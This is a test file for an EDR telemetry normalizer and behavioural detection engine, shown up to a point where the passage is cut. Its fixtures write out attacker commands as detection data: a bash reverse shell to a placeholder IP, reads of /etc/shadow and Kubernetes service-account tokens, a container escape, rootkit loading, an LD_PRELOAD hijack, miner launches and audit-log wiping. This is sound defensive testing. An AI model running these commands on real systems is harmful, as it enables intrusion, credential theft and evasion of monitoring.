import { randomUUID } from 'node:crypto';
import * as fc from 'fast-check';
import { describe, expect, it } from 'vitest';
import {
  buildProcessLineageTree,
  computeEdrDetectionFingerprint,
  computeEdrRawDigest,
  correlateRuntimeWithFindings,
  detectEdrProducer,
  EDR_BUILTIN_RULES,
  EDR_EVENT_KINDS,
  edrDetectionFromRow,
  edrEventFromRow,
  edrEventInputSchema,
  edrRecords,
  edrSensorFromRow,
  evaluateEdrEvents,
  formatProcessChain,
  getAncestorChain,
  ipMatchesCidr,
  normalizeAuditdEvent,
  normalizeEdrBatch,
  normalizeEdrEvent,
  normalizeFalcoEvent,
  normalizeIpAddress,
  normalizeOsqueryEvent,
  normalizePanoptesEbpfEvent,
  normalizeTetragonEvent,
  parseCidr,
  scrubTelemetrySecrets,
  type EdrEventInput,
  stripControlChars,
} from './edr.js';

function makeEvent(overrides: Partial<EdrEventInput>): EdrEventInput {
  const base = {
    producer: 'panoptes_ebpf' as const,
    event_kind: 'process_exec' as const,
    host: 'prod-web-01.northwind.example',
    observed_at: '2026-12-28T10:00:00.000Z',
    severity: 'info' as const,
    pid: 1000,
    ppid: 1,
    uid: 1000,
    gid: 1000,
    comm: 'worker',
    ...overrides,
  };
  return {
    ...base,
    raw_digest: overrides.raw_digest ?? computeEdrRawDigest(base),
  };
}

describe('edr multi-producer normalizers', () => {
  it('normalizes Panoptes native eBPF JSON and scrubs embedded secrets', () => {
    const raw = {
      producer: 'panoptes_ebpf',
      kind: 1,
      hostname: 'api-node-01.northwind.example',
      observed_at: '2026-12-28T11:00:00Z',
      pid: 4201,
      ppid: 4100,
      uid: 33,
      gid: 33,
      comm: 'curl',
      filename: '/usr/bin/curl',
      cmdline: `curl -H "Authorization: Bearer superSecretToken1234567890" https://example.com/?api_key=${['sk', 'live', 'abcdef1234567890'].join('_')}`,
      container_id: 'c0ntainer123456',
      image_digest: 'sha256:' + 'a'.repeat(64),
      k8s_namespace: 'prod',
      k8s_pod: 'api-service-7f9d',
    };
    expect(detectEdrProducer(raw)).toBe('panoptes_ebpf');
    const res = normalizeEdrEvent(raw);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.event.event_kind).toBe('process_exec');
    expect(res.event.host).toBe('api-node-01.northwind.example');
    expect(res.event.exe).toBe('/usr/bin/curl');
    expect(res.event.cmdline).not.toContain('superSecretToken1234567890');
    expect(res.event.cmdline).not.toContain(['sk', 'live', 'abcdef1234567890'].join('_'));
    expect(res.event.cmdline).toContain('[redacted]');
    expect(res.event.raw_digest).toMatch(/^[0-9a-f]{64}$/);
  });

  it('normalizes Cilium Tetragon process_exec and process_kprobe JSON', () => {
    const tetragonKprobe = {
      node_name: 'k8s-worker-02.northwind.example',
      time: '2026-12-28T11:05:00.000Z',
      process_kprobe: {
        process: {
          pid: 5120,
          uid: 33,
          binary: '/bin/sh',
          arguments: '-c cat /var/run/secrets/kubernetes.io/serviceaccount/token',
          cwd: '/app',
          pod: {
            namespace: 'prod',
            name: 'ledger-api-0',
            container: {
              id: 'containerd://abcdef0123456789',
              name: 'ledger-api',
              image: { id: 'sha256:' + 'b'.repeat(64) },
            },
          },
        },
        parent: {
          pid: 5100,
          uid: 33,
          binary: '/usr/sbin/nginx',
        },
        function_name: 'security_file_open',
        args: [{ file_arg: { path: '/var/run/secrets/kubernetes.io/serviceaccount/token' } }],
      },
    };
    expect(detectEdrProducer(tetragonKprobe)).toBe('tetragon');
    const ev = normalizeTetragonEvent(tetragonKprobe);
    expect(ev).not.toBeNull();
    expect(ev?.producer).toBe('tetragon');
    expect(ev?.event_kind).toBe('file_access');
    expect(ev?.container_id).toBe('abcdef0123456789');
    expect(ev?.target_path).toBe('/var/run/secrets/kubernetes.io/serviceaccount/token');
    expect(ev?.attrs?.parent_comm).toBe('nginx');
  });

  it('normalizes Falco JSON events', () => {
    const falco = {
      time: '2026-12-28T11:10:00.000Z',
      rule: 'Read sensitive file untrusted',
      priority: 'Critical',
      hostname: 'app-03.northwind.example',
      output: 'Sensitive file opened for reading by non-trusted program',
      output_fields: {
        'proc.pid': 8800,
        'proc.ppid': 8700,
        'user.uid': 1000,
        'group.gid': 1000,
        'proc.name': 'cat',
        'proc.exepath': '/usr/bin/cat',
        'proc.cmdline': 'cat /etc/shadow',
        'proc.pname': 'bash',
        'container.id': 'falco-ctr-1',
        'container.name': 'api',
        'k8s.ns.name': 'prod',
        'k8s.pod.name': 'api-pod-1',
        'fd.name': '/etc/shadow',
        'evt.type': 'openat',
      },
    };
    expect(detectEdrProducer(falco)).toBe('falco');
    const ev = normalizeFalcoEvent(falco);
    expect(ev).not.toBeNull();
    expect(ev?.severity).toBe('critical');
    expect(ev?.event_kind).toBe('file_access');
    expect(ev?.target_path).toBe('/etc/shadow');
    expect(ev?.container_id).toBe('falco-ctr-1');
  });

  it('normalizes Linux auditd JSON including hex proctitle and syscall numbers', () => {
    const hexCmd = Buffer.from('insmod\0/tmp/rootkit.ko', 'utf8').toString('hex');
    const auditd = {
      type: 'SYSCALL',
      timestamp: 1798456200,
      node: 'db-01.northwind.example',
      pid: 9101,
      ppid: 9000,
      uid: 0,
      gid: 0,
      comm: 'insmod',
      exe: '/sbin/insmod',
      syscall: 175,
      proctitle: hexCmd,
    };
    expect(detectEdrProducer(auditd)).toBe('auditd');
    const ev = normalizeAuditdEvent(auditd);
    expect(ev).not.toBeNull();
    expect(ev?.syscall).toBe('init_module');
    expect(ev?.event_kind).toBe('kernel_module');
    expect(ev?.cmdline).toBe('insmod /tmp/rootkit.ko');

    // New v2 kernel tracepoint event kinds via numeric eBPF ABI and x86_64 auditd syscalls
    expect(EDR_EVENT_KINDS).toHaveLength(13);
    expect(EDR_EVENT_KINDS).toContain('bpf_load');
    expect(EDR_EVENT_KINDS).toContain('io_uring_setup');
    expect(EDR_EVENT_KINDS).toContain('userfaultfd');

    const ebpfBpf = normalizePanoptesEbpfEvent({
      kind: 11,
      hostname: 'node-01.northwind.example',
      observed_at: '2026-12-28T11:15:00Z',
      pid: 9201,
      ppid: 1,
      uid: 0,
      gid: 0,
      comm: 'bpftool',
      flags: 5,
      syscall: 'bpf',
    });
    expect(ebpfBpf?.event_kind).toBe('bpf_load');
    expect(ebpfBpf?.attrs?.bpf_cmd).toBe(5);
    expect(ebpfBpf?.flags).toContain('BPF_PROG_LOAD');

    const ebpfIoUring = normalizePanoptesEbpfEvent({
      kind: 12,
      hostname: 'node-01.northwind.example',
      observed_at: '2026-12-28T11:15:01Z',
      pid: 9202,
      ppid: 1,
      uid: 1000,
      gid: 1000,
      comm: 'sh',
      entries: 64,
      syscall: 'io_uring_setup',
    });
    expect(ebpfIoUring?.event_kind).toBe('io_uring_setup');
    expect(ebpfIoUring?.attrs?.entries).toBe(64);

    const ebpfUffd = normalizePanoptesEbpfEvent({
      kind: 13,
      hostname: 'node-01.northwind.example',
      observed_at: '2026-12-28T11:15:02Z',
      pid: 9203,
      ppid: 1,
      uid: 1000,
      gid: 1000,
      comm: 'exploit',
      flags: 524288,
      syscall: 'userfaultfd',
    });
    expect(ebpfUffd?.event_kind).toBe('userfaultfd');
    expect(ebpfUffd?.attrs?.userfaultfd_flags).toBe(524288);

    expect(
      normalizeAuditdEvent({
        type: 'SYSCALL',
        timestamp: 1798456201,
        node: 'db-01.northwind.example',
        pid: 9301,
        comm: 'bpftool',
        syscall: 321,
      })?.event_kind
    ).toBe('bpf_load');
    expect(
      normalizeAuditdEvent({
        type: 'SYSCALL',
        timestamp: 1798456202,
        node: 'db-01.northwind.example',
        pid: 9302,
        comm: 'poc',
        syscall: 323,
      })?.event_kind
    ).toBe('userfaultfd');
    expect(
      normalizeAuditdEvent({
        type: 'SYSCALL',
        timestamp: 1798456203,
        node: 'db-01.northwind.example',
        pid: 9303,
        comm: 'sh',
        syscall: 425,
      })?.event_kind
    ).toBe('io_uring_setup');
  });

  it('normalizes osquery JSON and deduplicates batches', () => {
    const osq = {
      name: 'process_events',
      hostIdentifier: 'host-osq.northwind.example',
      unixTime: 1798456300,
      columns: {
        pid: '3301',
        parent: '3300',
        uid: '1000',
        gid: '1000',
        name: 'sh',
        path: '/bin/sh',
        cmdline: 'sh -c id',
        sha256: 'c'.repeat(64),
      },
    };
    expect(normalizeOsqueryEvent(osq)?.sha256).toBe('c'.repeat(64));
    const batch = normalizeEdrBatch([osq, osq, { bad: true }]);
    expect(batch.events).toHaveLength(1);
    expect(batch.duplicate_count).toBe(1);
    expect(batch.rejected).toHaveLength(1);
  });

  it('validates canonical edrEventInputSchema and rejects invalid inputs', () => {
    expect(
      edrEventInputSchema.safeParse({
        producer: 'panoptes_ebpf',
        event_kind: 'network_connect',
        host: 'web-1.northwind.example',
        observed_at: '2026-12-28T10:00:00Z',
        pid: 100,
        comm: 'curl',
        dest_ip: '::ffff:198.51.100.42',
        dest_port: 443,
      }).data?.dest_ip
    ).toBe('198.51.100.42');

    expect(
      edrEventInputSchema.safeParse({
        producer: 'panoptes_ebpf',
        event_kind: 'network_connect',
        host: 'web-1.northwind.example',
        observed_at: 'not-a-date',
        pid: -5,
        comm: 'curl',
      }).success
    ).toBe(false);
  });
});

describe('process lineage tree reconstruction', () => {
  it('reconstructs nginx -> sh -> curl -> chmod -> /tmp/payload chain accurately', () => {
    const events: EdrEventInput[] = [
      makeEvent({
        pid: 100,
        ppid: 1,
        comm: 'nginx',
        exe: '/usr/sbin/nginx',
        observed_at: '2026-12-28T10:00:00Z',
      }),
      makeEvent({
        pid: 101,
        ppid: 100,
        comm: 'sh',
        exe: '/bin/sh',
        observed_at: '2026-12-28T10:00:01Z',
      }),
      makeEvent({
        pid: 102,
        ppid: 101,
        comm: 'curl',
        exe: '/usr/bin/curl',
        observed_at: '2026-12-28T10:00:02Z',
      }),
      makeEvent({
        pid: 103,
        ppid: 102,
        comm: 'chmod',
        exe: '/bin/chmod',
        observed_at: '2026-12-28T10:00:03Z',
      }),
      makeEvent({
        pid: 104,
        ppid: 103,
        comm: 'payload',
        exe: '/tmp/payload',
        observed_at: '2026-12-28T10:00:04Z',
      }),
    ];
    const tree = buildProcessLineageTree(events);
    const chain = getAncestorChain(tree, 'prod-web-01.northwind.example', 104);
    expect(chain).toHaveLength(5);
    expect(formatProcessChain(chain)).toBe('nginx -> sh -> curl -> chmod -> /tmp/payload');
    expect(tree.total_cycles_broken).toBe(0);
  });

  it('protects against PID cycles and isolates container scopes', () => {
    const events: EdrEventInput[] = [
      makeEvent({ pid: 200, ppid: 201, comm: 'alpha', container_id: 'ctr-a' }),
      makeEvent({ pid: 201, ppid: 200, comm: 'beta', container_id: 'ctr-a' }),
      makeEvent({ pid: 300, ppid: 300, comm: 'selfie', container_id: 'ctr-a' }),
      makeEvent({ pid: 200, ppid: 1, comm: 'isolated', container_id: 'ctr-b' }),
    ];
    const tree = buildProcessLineageTree(events);
    expect(tree.total_cycles_broken).toBeGreaterThanOrEqual(2);
    const chainA = getAncestorChain(tree, 'prod-web-01.northwind.example', 200, 'ctr-a');
    expect(chainA.length).toBeLessThanOrEqual(2);
    const chainB = getAncestorChain(tree, 'prod-web-01.northwind.example', 200, 'ctr-b');
    expect(chainB.map((s) => s.comm)).toEqual(['isolated']);
  });
});

describe('22 deterministic kernel/container EDR behavioral rules', () => {
  it('catalogs all 22 built-in rules', () => {
    expect(EDR_BUILTIN_RULES).toHaveLength(22);
    const ids = new Set(EDR_BUILTIN_RULES.map((r) => r.rule_id));
    expect(ids.size).toBe(22);
  });

  it('fires every one of the 22 behavioral EDR rules with deterministic metadata', () => {
    const scenarios: { ruleId: string; events: EdrEventInput[]; expectWafHint?: boolean }[] = [
      {
        ruleId: 'edr:container_escape_ns_mount',
        events: [
          makeEvent({
            event_kind: 'namespace_escape',
            container_id: 'ctr-escape-1',
            comm: 'nsenter',
            syscall: 'setns',
            cmdline: 'nsenter --target 1 --mount --pid /bin/sh',
          }),
        ],
      },
      {
        ruleId: 'edr:docker_socket_access',
        events: [
          makeEvent({
            event_kind: 'file_access',
            container_id: 'ctr-sock-1',
            comm: 'curl',
            target_path: '/var/run/docker.sock',
          }),
        ],
      },
      {
        ruleId: 'edr:fileless_memfd_exec',
        events: [
          makeEvent({
            event_kind: 'memfd_exec',
            comm: 'python3',
            exe: '/proc/self/fd/3',
            syscall: 'memfd_create',
          }),
        ],
      },
      {
        ruleId: 'edr:k8s_serviceaccount_token_theft',
        events: [
          makeEvent({
            event_kind: 'file_access',
            comm: 'curl',
            k8s_namespace: 'prod',
            k8s_pod: 'api-1',
            target_path: '/var/run/secrets/kubernetes.io/serviceaccount/token',
          }),
        ],
      },
      {
        ruleId: 'edr:credential_file_access',
        events: [
          makeEvent({
            event_kind: 'file_access',
            comm: 'python3',
            target_path: '/etc/shadow',
          }),
        ],
      },
      {
        ruleId: 'edr:web_or_db_spawns_shell',
        expectWafHint: true,
        events: [
          makeEvent({ pid: 500, ppid: 1, comm: 'nginx', exe: '/usr/sbin/nginx' }),
          makeEvent({
            pid: 501,
            ppid: 500,
            comm: 'sh',
            exe: '/bin/sh',
            cmdline: 'sh -c id',
            observed_at: '2026-12-28T10:00:01.000Z',
            attrs: { route: '/api/v1/export' },
          }),
        ],
      },
      {
        ruleId: 'edr:reverse_shell_network_pattern',
        events: [
          makeEvent({
            event_kind: 'network_connect',
            comm: 'bash',
            cmdline: 'bash -i >& /dev/tcp/198.51.100.55/4444 0>&1',
            dest_ip: '198.51.100.55',
            dest_port: 4444,
            protocol: 'tcp',
          }),
        ],
      },
      {
        ruleId: 'edr:cloud_imds_metadata_access',
        expectWafHint: true,
        events: [
          makeEvent({
            event_kind: 'network_connect',
            comm: 'node',
            dest_ip: 'fd00:ec2::254',
            dest_port: 80,
            attrs: { route: '/api/v1/fetch' },
          }),
        ],
      },
      {
        ruleId: 'edr:ptrace_process_injection',
        events: [
          makeEvent({
            event_kind: 'ptrace',
            pid: 700,
            comm: 'injector',
            syscall: 'ptrace',
            attrs: { target_pid: 412 },
          }),
        ],
      },
      {
        ruleId: 'edr:kernel_module_load',
        events: [
          makeEvent({
            event_kind: 'kernel_module',
            comm: 'insmod',
            syscall: 'finit_module',
            cmdline: 'insmod /tmp/kmod.ko',
          }),
        ],
      },
      {
        ruleId: 'edr:tmp_or_shm_binary_exec',
        events: [
          makeEvent({
            event_kind: 'process_exec',
            container_id: 'ctr-drift-1',
            comm: 'stage2',
            exe: '/dev/shm/stage2',
          }),
        ],
      },
      {
        ruleId: 'edr:privilege_escalation_uid0',
        events: [
          makeEvent({ pid: 800, ppid: 1, uid: 1000, comm: 'app', exe: '/usr/bin/app' }),
          makeEvent({
            pid: 801,
            ppid: 800,
            uid: 0,
            comm: 'sh',
            exe: '/bin/sh',
            observed_at: '2026-12-28T10:00:02.000Z',
          }),
        ],
      },
      {
        ruleId: 'edr:persistence_cron_or_systemd',
        events: [
          makeEvent({
            event_kind: 'file_access',
            comm: 'sh',
            target_path: '/etc/cron.d/backdoor',
            flags: ['O_WRONLY', 'O_CREAT'],
          }),
        ],
      },
      {
        ruleId: 'edr:cryptominer_stratum_activity',
        events: [
          makeEvent({
            event_kind: 'network_connect',
            comm: 'worker',
            cmdline: './worker --donate-level 1 -o stratum+tcp://pool.example:3333',
            dest_ip: '203.0.113.77',
            dest_port: 3333,
          }),
        ],
      },
      {
        ruleId: 'edr:defense_evasion_log_tamper',
        events: [
          makeEvent({
            event_kind: 'process_exec',
            comm: 'auditctl',
            cmdline: 'auditctl -D',
          }),
        ],
      },
      {
        ruleId: 'edr:sensitive_env_harvest',
        events: [
          makeEvent({
            event_kind: 'file_access',
            pid: 910,
            comm: 'python3',
            target_path: '/proc/1/environ',
          }),
        ],
      },
      {
        ruleId: 'edr:rogue_bpf_program_load',
        events: [
          makeEvent({
            event_kind: 'bpf_load',
            pid: 920,
            uid: 0,
            comm: 'rogue_ebpf',
            syscall: 'bpf',
            attrs: { bpf_cmd: 5 },
          }),
        ],
      },
      {
        ruleId: 'edr:io_uring_evasion_channel',
        events: [
          makeEvent({
            event_kind: 'io_uring_setup',
            pid: 921,
            container_id: 'ctr-uring-1',
            comm: 'bash',
            syscall: 'io_uring_setup',
            attrs: { entries: 128 },
          }),
        ],
      },
      {
        ruleId: 'edr:userfaultfd_kernel_exploit_primitive',
        events: [
          makeEvent({
            event_kind: 'userfaultfd',
            pid: 922,
            uid: 1000,
            container_id: 'ctr-uffd-1',
            comm: 'race_poc',
            syscall: 'userfaultfd',
            attrs: { userfaultfd_flags: 524288 },
          }),
        ],
      },
      {
        ruleId: 'edr:cloud_imds_v1_credential_theft',
        expectWafHint: true,
        events: [
          makeEvent({
            event_kind: 'network_connect',
            pid: 923,
            comm: 'node',
            dest_ip: '100.100.100.200',
            dest_port: 80,
            attrs: { route: '/api/v1/proxy' },
          }),
        ],
      },
      {
        ruleId: 'edr:ld_preload_hijack',
        events: [
          makeEvent({
            event_kind: 'process_exec',
            pid: 924,
            comm: 'env',
            cmdline: 'LD_PRELOAD=/dev/shm/hook.so /usr/bin/id',
          }),
        ],
      },
      {
        ruleId: 'edr:crypto_miner_stratum_behavior',
        events: [
          makeEvent({
            event_kind: 'network_connect',
            pid: 925,
            comm: 'xmrig',
            cmdline: 'xmrig --donate-level 1 -o stratum+tcp://pool.northwind.example:14444',
            dest_ip: '203.0.113.88',
            dest_port: 14444,
          }),
        ],
      },
    ];

    for (const scenario of scenarios) {
      const detections = evaluateEdrEvents(scenario.events);
      const match = detections.find((d) => d.rule_id === scenario.ruleId);
      expect(match, `Expected ${scenario.ruleId} to fire`).toBeDefined();
      expect(match?.fingerprint).toMatch(/^[0-9a-f]{64}$/);
      expect(match?.mitre_techniques.length).toBeGreaterThan(0);
      expect(match?.process_chain.length).toBeGreaterThan(0);
      if (scenario.expectWafHint) {
        expect(match?.waf_mitigation_hint).not.toBeNull();
        expect(match?.waf_mitigation_hint?.classification).toBe('temporary_mitigation');
        expect(match?.waf_mitigation_hint?.is_remediation).toBe(false);
        expect(match?.waf_mitigation_hint?.remediation_required).toBe(true);
      }
    }

    // Verify additional LD_PRELOAD write to /etc/ld.so.preload and AWS/IPv6 IMDSv1 port 80 variants
    const preloadWriteDets = evaluateEdrEvents([
      makeEvent({
        event_kind: 'file_access',
        comm: 'sh',
        target_path: '/etc/ld.so.preload',
        flags: ['O_WRONLY', 'O_CREAT'],
      }),
    ]);
    expect(preloadWriteDets.some((d) => d.rule_id === 'edr:ld_preload_hijack')).toBe(true);

    const imdsV4Dets = evaluateEdrEvents([
      makeEvent({
        event_kind: 'network_connect',
        comm: 'curl',
        dest_ip: '169.254.169.254',
        dest_port: 80,
      }),
    ]);
    expect(imdsV4Dets.some((d) => d.rule_id === 'edr:cloud_imds_v1_credential_theft')).toBe(true);
  });

  it('suppresses expected benign system daemon behavior and deduplicates repeated hits', () => {
    const benign: EdrEventInput[] = [
      makeEvent({ event_kind: 'file_access', comm: 'sshd', target_path: '/etc/shadow', uid: 0 }),
      makeEvent({
        event_kind: 'file_access',
        comm: 'dockerd',
        target_path: '/var/run/docker.sock',
        uid: 0,
      }),
      makeEvent({
        event_kind: 'network_connect',
        comm: 'cloud-init',
        dest_ip: '169.254.169.254',
        dest_port: 80,
      }),
      makeEvent({
        event_kind: 'network_connect',
        comm: 'node',
        dest_ip: '127.0.0.1',
        dest_port: 3333,
      }),
      makeEvent({
        event_kind: 'bpf_load',
        comm: 'cilium-agent',
        uid: 0,
        syscall: 'bpf',
        attrs: { bpf_cmd: 5 },
      }),
      makeEvent({
        event_kind: 'bpf_load',
        comm: 'metrics_collector',
        uid: 0,
        syscall: 'bpf',
        attrs: { bpf_cmd: 1 }, // BPF_MAP_LOOKUP_ELEM, not BPF_PROG_LOAD
      }),
      makeEvent({
        event_kind: 'io_uring_setup',
        comm: 'postgres',
        uid: 999,
        syscall: 'io_uring_setup',
        attrs: { entries: 256 },
      }),
      makeEvent({
        event_kind: 'userfaultfd',
        comm: 'qemu-kvm',
        uid: 0,
        syscall: 'userfaultfd',
      }),
    ];
    expect(evaluateEdrEvents(benign)).toHaveLength(0);

    const repeated = [
      makeEvent({
        event_kind: 'file_access',
        container_id: 'ctr-dup',
        comm: 'curl',
        target_path: '/var/run/docker.sock',
        observed_at: '2026-12-28T10:00:00Z',
      }),
      makeEvent({
        event_kind: 'file_access',
        container_id: 'ctr-dup',
        comm: 'curl',
        target_path: '/var/run/docker.sock',
        observed_at: '2026-12-28T10:01:00Z',
      }),
    ];
    const dets = evaluateEdrEvents(repeated);
    expect(dets).toHaveLength(1);
    expect(dets[0]?.event_count).toBe(2);
    expect(dets[0]?.runtime_evidence.raw_digests).toHaveLength(2);
  });
});

describe('runtime-to-finding correlation', () => {
  it('flags open static findings as Runtime Confirmed / Actively Exercised and skips closed findings', () => {
    const digest = 'sha256:' + 'd'.repeat(64);
    const events: EdrEventInput[] = [
      makeEvent({
        pid: 10,
        ppid: 1,
        comm: 'node',
        image_digest: digest,
        k8s_namespace: 'prod',
        k8s_pod: 'api-0',
      }),
      makeEvent({
        pid: 11,
        ppid: 10,
        comm: 'sh',
        exe: '/bin/sh',
        image_digest: digest,
        k8s_namespace: 'prod',
        k8s_pod: 'api-0',
        observed_at: '2026-12-28T10:00:01Z',
        attrs: { route: '/api/v1/render' },
      }),
    ];
    const detections = evaluateEdrEvents(events);
    const correlated = correlateRuntimeWithFindings(detections, [
      {
        id: randomUUID(),
        rule_id: 'panoptes:cmd-injection',
        title: 'Unsanitized child_process.exec in render route',
        severity: 'high',
        status: 'open',
        image_digest: digest,
        k8s_namespace: 'prod',
        k8s_pod: 'api-0',
        route: '/api/v1/render',
      },
      {
        id: randomUUID(),
        rule_id: 'panoptes:old-fixed',
        title: 'Already patched issue',
        severity: 'high',
        status: 'fixed',
        image_digest: digest,
      },
    ]);

    expect(correlated).toHaveLength(1);
    expect(correlated[0]?.runtime_confirmed).toBe(true);
    expect(correlated[0]?.actively_exercised).toBe(true);
    expect(correlated[0]?.effective_severity).toBe('critical');
    expect(correlated[0]?.risk_boost).toBe(40);
    expect(correlated[0]?.match_reasons).toEqual(['image_digest', 'k8s_pod', 'route']);
    expect(correlated[0]?.waf_mitigation_recommended).toBe(true);
  });
});

describe('edrRecords TableRecords contract & untrusted wrapping', () => {
  it('keeps row and schema shapes identical and wraps untrusted fields', () => {
    for (const [name, table] of Object.entries(edrRecords)) {
      const rowKeys = Object.keys(table.row.shape).sort();
      const schemaKeys = Object.keys(table.schema.shape).sort();
      expect(schemaKeys, name).toEqual(rowKeys);
      for (const key of table.untrusted) expect(rowKeys, name).toContain(key);
    }

    const now = new Date();
    const sensor = edrSensorFromRow({
      id: randomUUID(),
      sensor_key: 'ebpf-prod-01',
      producer: 'panoptes_ebpf',
      hostname: 'prod-01.northwind.example',
      os_kernel: '6.8.0-linux',
      arch: 'amd64',
      sensor_version: '1.5.0',
      status: 'online',
      ebpf_programs: ['sched_process_exec', 'sys_enter_openat'],
      events_ingested: '100000',
      events_dropped: '0',
      labels: { env: 'prod' },
      last_heartbeat_at: now,
      created_at: now,
      updated_at: now,
    });
    expect(sensor.hostname).toEqual({ untrusted: true, text: 'prod-01.northwind.example' });
    expect(sensor.labels.untrusted).toBe(true);

    const ev = edrEventFromRow({
      id: '9007199254740995',
      observed_at: now,
      received_at: now,
      sensor_id: randomUUID(),
      producer: 'panoptes_ebpf',
      event_kind: 'process_exec',
      severity: 'high',
      hostname: 'prod-01.northwind.example',
      pid: 100,
      ppid: 1,
      uid: 0,
      gid: 0,
      comm: 'sh',
      exe: '/bin/sh',
      cmdline: 'sh -c id',
      sha256: 'e'.repeat(64),
      cgroup_id: null,
      container_id: 'ctr-1',
      image_digest: null,
      k8s_namespace: 'prod',
      k8s_pod: 'api-0',
      target_path: null,
      dest_ip: null,
      dest_port: null,
      syscall: 'execve',
      mitre_techniques: ['T1059.004'],
      attrs: { route: '/api' },
      raw_digest: 'f'.repeat(64),
    });
    expect(ev.comm).toEqual({ untrusted: true, text: 'sh' });
    expect(ev.cmdline).toEqual({ untrusted: true, text: 'sh -c id' });
    expect(ev.target_path).toBeNull();

    const det = edrDetectionFromRow({
      id: randomUUID(),
      fingerprint: 'a'.repeat(64),
      rule_id: 'edr:web_or_db_spawns_shell',
      sensor_id: null,
      hostname: 'prod-01.northwind.example',
      container_id: 'ctr-1',
      image_digest: null,
      severity: 'critical',
      status: 'open',
      title: 'Web process spawned shell',
      summary: 'nginx spawned sh',
      mitre_techniques: ['T1190', 'T1059.004'],
      process_chain: [{ pid: 10, comm: 'nginx' }],
      runtime_evidence: { pid: 11 },
      event_count: 1,
      linked_finding_id: null,
      case_id: null,
      first_seen_at: now,
      last_seen_at: now,
      created_at: now,
      updated_at: now,
      triaged_at: null,
      triaged_severity: null,
    });
    expect(det.title).toEqual({ untrusted: true, text: 'Web process spawned shell' });
    expect(det.summary).toEqual({ untrusted: true, text: 'nginx spawned sh' });
    expect(det.process_chain.untrusted).toBe(true);
  });
});

/** The fastest of five runs. A busy machine can stall one of them; a slow pattern slows them all. */
function fastestScrub(text: string): { result: string; ms: number } {
  let result = '';
  let ms = Infinity;
  for (let run = 0; run < 5; run += 1) {
    const start = performance.now();
    result = scrubTelemetrySecrets(text);
    ms = Math.min(ms, performance.now() - start);
  }
  return { result, ms };
}

describe('edr IP/CIDR, fuzz, and ReDoS timing resilience', () => {
  it('never cuts a surrogate pair in half at the length bound', () => {
    for (const limit of [1, 2, 3, 4, 5]) {
      const cut = stripControlChars('ab\u{1f600}cd', limit);
      expect(cut.isWellFormed()).toBe(true);
      expect(cut.length).toBeLessThanOrEqual(limit);
    }
    expect(stripControlChars('ab\u{1f600}cd', 3)).toBe('ab');
    expect(stripControlChars('ab\u{1f600}cd', 4)).toBe('ab\u{1f600}');
  });

  it('handles IPv4/IPv6 normalization and CIDR math accurately', () => {
    expect(normalizeIpAddress('2001:0db8:0000:0000:0000:0000:0000:0001')).toBe('2001:db8::1');
    expect(normalizeIpAddress('::ffff:198.51.100.7')).toBe('198.51.100.7');
    const v4Cidr = parseCidr('198.51.100.0/24');
    const v6Cidr = parseCidr('2001:db8::/32');
    expect(v4Cidr).not.toBeNull();
    expect(v6Cidr).not.toBeNull();
    if (v4Cidr && v6Cidr) {
      expect(ipMatchesCidr('198.51.100.99', v4Cidr)).toBe(true);
      expect(ipMatchesCidr('198.51.101.1', v4Cidr)).toBe(false);
      expect(ipMatchesCidr('2001:db8:abcd::1', v6Cidr)).toBe(true);
      expect(ipMatchesCidr('2001:db9::1', v6Cidr)).toBe(false);
    }

    // IPv4-mapped IPv6 CIDRs (::ffff:0:0/96 with prefix >= 96) normalize to IPv4
    const mappedSlash120 = parseCidr('::ffff:192.0.2.0/120');
    expect(mappedSlash120).not.toBeNull();
    expect(mappedSlash120?.version).toBe(4);
    expect(mappedSlash120?.prefix).toBe(24);
    expect(mappedSlash120?.canonical).toBe('192.0.2.0/24');
    if (mappedSlash120) {
      expect(ipMatchesCidr('192.0.2.42', mappedSlash120)).toBe(true);
      expect(ipMatchesCidr('::ffff:192.0.2.42', mappedSlash120)).toBe(true);
      expect(ipMatchesCidr('192.0.3.1', mappedSlash120)).toBe(false);
    }

    const mappedSlash128 = parseCidr('::ffff:203.0.113.10/128');
    expect(mappedSlash128?.version).toBe(4);
    expect(mappedSlash128?.prefix).toBe(32);
    expect(mappedSlash128?.canonical).toBe('203.0.113.10/32');
    if (mappedSlash128) {
      expect(ipMatchesCidr('203.0.113.10', mappedSlash128)).toBe(true);
      expect(ipMatchesCidr('::ffff:203.0.113.10', mappedSlash128)).toBe(true);
      expect(ipMatchesCidr('203.0.113.11', mappedSlash128)).toBe(false);
    }

    const mappedHex = parseCidr('::ffff:c000:0200/120');
    expect(mappedHex?.version).toBe(4);
    expect(mappedHex?.canonical).toBe('192.0.2.0/24');

    const mappedSlash96 = parseCidr('::ffff:0:0/96');
    expect(mappedSlash96?.version).toBe(4);
    expect(mappedSlash96?.prefix).toBe(0);
    expect(mappedSlash96?.canonical).toBe('0.0.0.0/0');

    // Non-mapped or prefix < 96 stays IPv6
    const mappedShortPrefix = parseCidr('::ffff:0:0/80');
    expect(mappedShortPrefix?.version).toBe(6);
    expect(mappedShortPrefix?.prefix).toBe(80);
  });

  it('decodes native Linux file-open numeric bitmasks without conflating non-file flags', () => {
    // O_WRONLY | O_CREAT | O_TRUNC = 0x241 -> triggers write-sensitive rules identically to symbolic flags
    const numericPreloadWrite = normalizePanoptesEbpfEvent({
      producer: 'panoptes_ebpf',
      kind: 2,
      host: 'prod-web-01.northwind.example',
      observed_at: '2026-12-28T10:00:00Z',
      pid: 4100,
      ppid: 1,
      uid: 0,
      comm: 'sh',
      syscall: 'openat',
      target_path: '/etc/ld.so.preload',
      flags: 0x241,
    });
    expect(numericPreloadWrite?.flags).toEqual(['O_WRONLY', 'O_CREAT', 'O_TRUNC']);
    expect(numericPreloadWrite?.attrs?.raw_flags).toBe(0x241);
    const preloadDets = numericPreloadWrite ? evaluateEdrEvents([numericPreloadWrite]) : [];
    expect(preloadDets.some((d) => d.rule_id === 'edr:ld_preload_hijack')).toBe(true);
    expect(preloadDets.some((d) => d.rule_id === 'edr:persistence_cron_or_systemd')).toBe(true);

    // Individual Linux write bitmasks: O_WRONLY=0x1, O_RDWR=0x2, O_CREAT=0x40, O_TRUNC=0x200, O_APPEND=0x400
    for (const [mask, expectedFlag] of [
      [0x1, 'O_WRONLY'],
      [0x2, 'O_RDWR'],
      [0x40, 'O_CREAT'],
      [0x200, 'O_TRUNC'],
      [0x400, 'O_APPEND'],
    ] as const) {
      const ev = normalizePanoptesEbpfEvent({
        producer: 'panoptes_ebpf',
        event_kind: 'file_open',
        host: 'prod-web-01.northwind.example',
        observed_at: '2026-12-28T10:00:01Z',
        pid: 4101,
        ppid: 1,
